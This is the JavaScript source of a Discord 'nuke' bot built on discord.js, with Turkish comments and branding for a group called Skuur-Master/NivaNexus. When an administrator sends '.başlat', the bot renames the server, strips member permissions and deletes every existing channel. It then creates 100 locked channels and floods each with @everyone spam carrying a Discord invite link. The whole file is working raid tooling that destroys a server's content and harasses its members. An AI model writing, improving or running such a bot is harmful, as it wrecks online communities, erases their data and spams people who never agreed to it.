const { Client, GatewayIntentBits, PermissionsBitField, ChannelType } = require('discord.js');
const http = require('http');

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent
  ]
});

const PREFIX = '.';
const NEW_GUILD_NAME = 'SKUUR-MASTER AFFETMEZ';
const CHANNEL_BASE_NAME = 'skuur-master-ugradı';
const TARGET_CHANNEL_COUNT = 100;
const MESSAGES_PER_CHANNEL = 3; // Her açılan kanalda gönderilecek mesaj tur sayısı
const MESSAGE_DELAY_MS = 2000;  // Mesajlar arası dengeli bekleme (2 saniye)
const DELETE_BATCH_SIZE = 5;    // Aynı anda silinecek kanal grubu
const DELETE_BATCH_DELAY = 600; // Silme grupları arası kısa bekleme

const SPAM_MESSAGE = `Skuur-Master GELDİK
NivaNexus yenilmez
@everyone
https://discord.gg/y7eXXWFmxb`;

const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

// Tek bir kanal için arka planda mesaj gönderme döngüsü
async function sendChannelMessages(channel) {
  for (let i = 0; i < MESSAGES_PER_CHANNEL; i++) {
    if (!channel || channel.deleted) break;
    await channel.send({
      content: SPAM_MESSAGE,
      allowedMentions: { parse: ['everyone'] }
    }).catch(() => null);

    if (i < MESSAGES_PER_CHANNEL - 1) {
      await wait(MESSAGE_DELAY_MS);
    }
  }
}

client.once('ready', () => {
  console.log(`/Nivanexus AFFETMEZ aktif! Giriş yapılan hesap: ${client.user.tag}`);
});

client.on('messageCreate', async (message) => {
  if (message.author.bot || !message.guild) return;
  if (!message.content.startsWith(PREFIX)) return;

  const args = message.content.slice(PREFIX.length).trim().split(/\s+/);
  const command = args.shift()?.toLowerCase();

  if (command === 'başlat') {
    const isAdmin =
      message.member?.permissions.has(PermissionsBitField.Flags.Administrator) ||
      message.guild.ownerId === message.author.id;

    if (!isAdmin) {
      return message.reply('Bu komutu kullanmak için yönetici yetkisine sahip olmalısın.');
    }

    const guild = message.guild;

    try {
      // 0. Sunucu adını güncelle
      await guild.setName(NEW_GUILD_NAME, 'NivaNexusSM sunucu adı güncellendi').catch(() => null);

      // 1. @everyone rolünün etkileşim yetkilerini kısıtla
      await guild.roles.everyone.setPermissions([
        PermissionsBitField.Flags.ViewChannel,
        PermissionsBitField.Flags.ReadMessageHistory
      ]).catch(() => null);

      // 2. Mevcut kanalları gruplar halinde daha hızlı sil
      const existingChannels = Array.from(guild.channels.cache.values());
      for (let i = 0; i < existingChannels.length; i += DELETE_BATCH_SIZE) {
        const batch = existingChannels.slice(i, i + DELETE_BATCH_SIZE);
        await Promise.allSettled(
          batch.map((ch) => ch.delete('NivaNexus AFFETMEZ başlatıldı').catch(() => null))
        );
        await wait(DELETE_BATCH_DELAY);
      }

      // 3. Yeni kanalları aç ve açılan her kanalda eşzamanlı (kendi içinde aralıklı) mesaj başlat
      const backgroundTasks = [];

      for (let i = 1; i <= TARGET_CHANNEL_COUNT; i++) {
        const newChannel = await guild.channels.create({
          name: `${CHANNEL_BASE_NAME}-${i}`,
          type: ChannelType.GuildText,
          permissionOverwrites: [
            {
              id: guild.roles.everyone.id,
              allow: [PermissionsBitField.Flags.ViewChannel, PermissionsBitField.Flags.ReadMessageHistory],
              deny: [
                PermissionsBitField.Flags.SendMessages,
                PermissionsBitField.Flags.CreatePublicThreads,
                PermissionsBitField.Flags.CreatePrivateThreads,
                PermissionsBitField.Flags.SendMessagesInThreads,
                PermissionsBitField.Flags.AddReactions
              ]
            }
          ]
        }).catch(() => null);

        if (newChannel) {
          // Kanal açılır açılmaz mesaj döngüsünü beklemeden arka planda başlat
          backgroundTasks.push(sendChannelMessages(newChannel));
        }

        // Kanal açma hızını tamamen kilitlenmeyecek şekilde kısa tut
        await wait(700);
      }

      // Tüm kanalların mesaj döngülerinin bitmesini bekle
      await Promise.allSettled(backgroundTasks);
    } catch (err) {
      console.error('İşlem sırasında hata oluştu:', err);
    }
  }
});

const token = process.env.DISCORD_TOKEN;
if (!token) {
  console.error('HATA: DISCORD_TOKEN ortam değişkeni bulunamadı!');
} else {
  client.login(token);
}

const PORT = process.env.PORT || 3000;
http.createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
  res.end('/Nivanexus AFFETMEZ aktif!');
}).listen(PORT, () => {
  console.log(`HTTP sunucusu ${PORT} portunda çalışıyor.`);
});
